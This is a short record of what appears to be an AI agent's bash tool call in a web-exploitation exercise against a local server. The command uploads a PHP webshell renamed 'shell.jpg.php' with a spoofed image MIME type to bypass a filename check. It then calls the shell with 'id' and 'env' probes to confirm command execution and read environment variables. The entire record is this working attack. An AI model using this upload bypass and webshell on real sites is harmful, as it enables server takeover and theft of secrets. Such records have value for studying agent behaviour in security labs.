# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cd /tmp/xb || exit 1\nU=http://127.0.0.1:32975\ncp shell.php.jpg shell.jpg.php\nprintf '===== upload shell.jpg.php =====\\n'\ncurl -s -m 15 -F 'userfile=@shell.jpg.php;type=image/jpeg' -F 'submit=Upload Image' $U/index.php | tr -d '\\r' | grep -Eo \"href='[^']*'|Invalid Image file\"\nprintf '\\n===== exec probes =====\\n'\nfor q in '' '?c=id' '?c=env'; do\n  printf 'GET /upload/shell.jpg.php%s\\n' \"$q\"\n  curl -s -i -m 15 \"$U/upload/shell.jpg.php$q\" | head -20\n  printf '\\n---\\n'\ndone\nprintf '\\n===== END =====\\n'","directly_call_reason":"利用“文件名包含 .jpg”校验缺陷上传末尾为 .php 的载马并验证执行","identifier":"upload_shell_jpg_php","timeout":60},"identifier":"upload_shell_jpg_php"}
```

